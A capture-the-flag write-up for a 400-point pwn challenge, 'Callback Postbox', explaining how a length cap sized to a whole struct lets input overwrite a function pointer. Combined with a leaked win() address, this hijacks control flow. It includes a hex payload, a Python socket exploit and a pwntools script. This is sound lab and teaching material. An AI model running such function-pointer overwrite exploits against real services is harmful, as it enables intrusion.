# Callback Postbox — Solution

**Category:** Pwn | **Points:** 400 | **Type:** DynamicContainer (isolated TCP service, `fixture.c` provided; `callbackpostbox` is a ZIP of `fixture.c` + `PROTOCOL.txt`)

## Flag

Not recorded in our notes. The flag is per-team and dynamic, so run the exploit below against your live instance to get it. The README gives the format as `PCC{64 uppercase hex}`. Our other solved fixtures returned flags with a `TAS{…}` prefix.

---

## Vulnerability / Concept

**Struct buffer overflow → function-pointer overwrite, with a free address leak.**

The postbox keeps a 16-byte `label` and, **right after it**, a function pointer `callback` that is called at the end. The copy length is capped at `sizeof(s)`, the size of the **whole struct (24 bytes)**, not at `sizeof(s.label)` (16). Bytes 16–23 of your input therefore overwrite `callback`. The service also prints the runtime address of `win()` in its banner, so PIE/ASLR give no protection. Put that address into `callback` and the program calls `win()`, which prints the flag.

### Vulnerable code (from `fixture.c`, reformatted)

```c
printf("delivery=%p\n", (void*)win);            // LEAK: runtime address of win()

/* request line = ASCII hex, 2 chars per byte -> data[], n = byte count */
for (i = 0; line[i] && line[i+1] && n < sizeof(data); i += 2) { ... data[n++] = x; }

struct {
    unsigned char label[16];                     // offset 0..15
    void (*callback)(void);                      // offset 16..23 (8-byte pointer)
} s;
memset(&s, 0, sizeof(s));
s.callback = deny;
if (n > sizeof(s)) n = sizeof(s);                // BUG: caps at 24, not 16
memcpy(s.label, data, n);                        // bytes 16..23 overwrite callback
s.callback();                                    // -> win() -> puts(flag)
```

Memory layout of `s`:

```
+0x00 ┌──────────────────────────┐
      │ label[16]  <- 16 x 0x41  │
+0x10 ├──────────────────────────┤
      │ callback   <- p64(win)   │   (was &deny)
+0x18 └──────────────────────────┘
```

---

## Step-by-step Procedure

1. **Connect** to the instance. The first line is the banner, e.g. `delivery=0x623688c13249`. **This is the address of `win()`** in this process.
2. **Parse the address** as hex. Every connection starts a new process with a new ASLR base, so use the address from **this** connection and send the payload on the **same** socket.
3. **Work out the offset.** `label` is 16 bytes and `callback` follows at offset 16. On x86-64 a pointer is 8 bytes.
4. **Build the 24-byte payload:**
   - 16 bytes of filler (`0x41` × 16)
   - the `win` address packed as a **little-endian 64-bit** integer (`struct.pack('<Q', addr)`). The top two bytes of a user-space pointer are `00 00`. That is fine because the input is hex text, so zero bytes travel without trouble.
5. **Hex-encode** the 24 bytes (48 hex chars) and send them as one line ending in `\n`.
6. **Read the reply.** `s.callback()` jumps to `win()`, which prints the flag.

---

## Key Insight

> The length cap protects the **struct**, not the **buffer**. `sizeof(s)` covers the label *and* the pointer, so the "bounded" copy still writes 8 bytes of attacker data into a code pointer. The banner leaks the exact target address, so no brute force or info-leak stage is needed.

---

## Payload / Commands

### Payload format (hex line, 48 chars)

```
41414141414141414141414141414141  +  <win address, 8 bytes little-endian, hex>
```

### Worked example (from our local run)

Banner `delivery=0x623688c13249` →

```
414141414141414141414141414141414932c18836620000
```

(`0x0000623688c13249` little-endian = `49 32 c1 88 36 62 00 00`.) The address changes on every connection, so **do not reuse this exact string**. Always rebuild it from the banner you just received.

### Python exploit (same logic as `exploit.py`)

```python
#!/usr/bin/env python3
import socket, struct, sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "localhost"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 1337

s = socket.create_connection((HOST, PORT))
banner = s.recv(1024).decode().strip()            # "delivery=0x...."
print("[*] Banner:", banner)

win_addr = int(banner.split("=")[1], 16)          # leaked &win
print(f"[*] win() @ {win_addr:#x}")

payload = "41" * 16 + struct.pack("<Q", win_addr).hex()   # 16 filler + p64(win)
print("[*] Payload:", payload)
s.sendall((payload + "\n").encode())

print("[+] Flag:", s.recv(4096).decode().strip())
s.close()
```

Run: `python3 exploit.py HOST PORT`

With pwntools:

```python
from pwn import *
io = remote(HOST, PORT)
win = int(io.recvline().split(b"=")[1], 16)
io.sendline((b"A" * 16 + p64(win)).hex().encode())
print(io.recvline().decode())
```

---

## Verification

1. **Local test** (Linux/WSL). Compile `fixture.c` (`gcc -w -o cp fixture.c`), write `PCC{TEST}\n` to its stdin, read the `delivery=` line, and send the hex payload built from it. On our local run:
   ```
   delivery=0x623688c13249
   414141414141414141414141414141414932c18836620000
   PCC{TEST}
   ```
2. **Live:** the reply is a single line, `<PREFIX>{` + 64 uppercase hex + `}`. If you see `denied`, the callback was not overwritten (payload shorter than 24 bytes). If the connection drops with no output, the address bytes were wrong, e.g. big-endian packing or an address from an earlier connection.
3. Submit the flag on the platform. A correct flag is accepted at once.
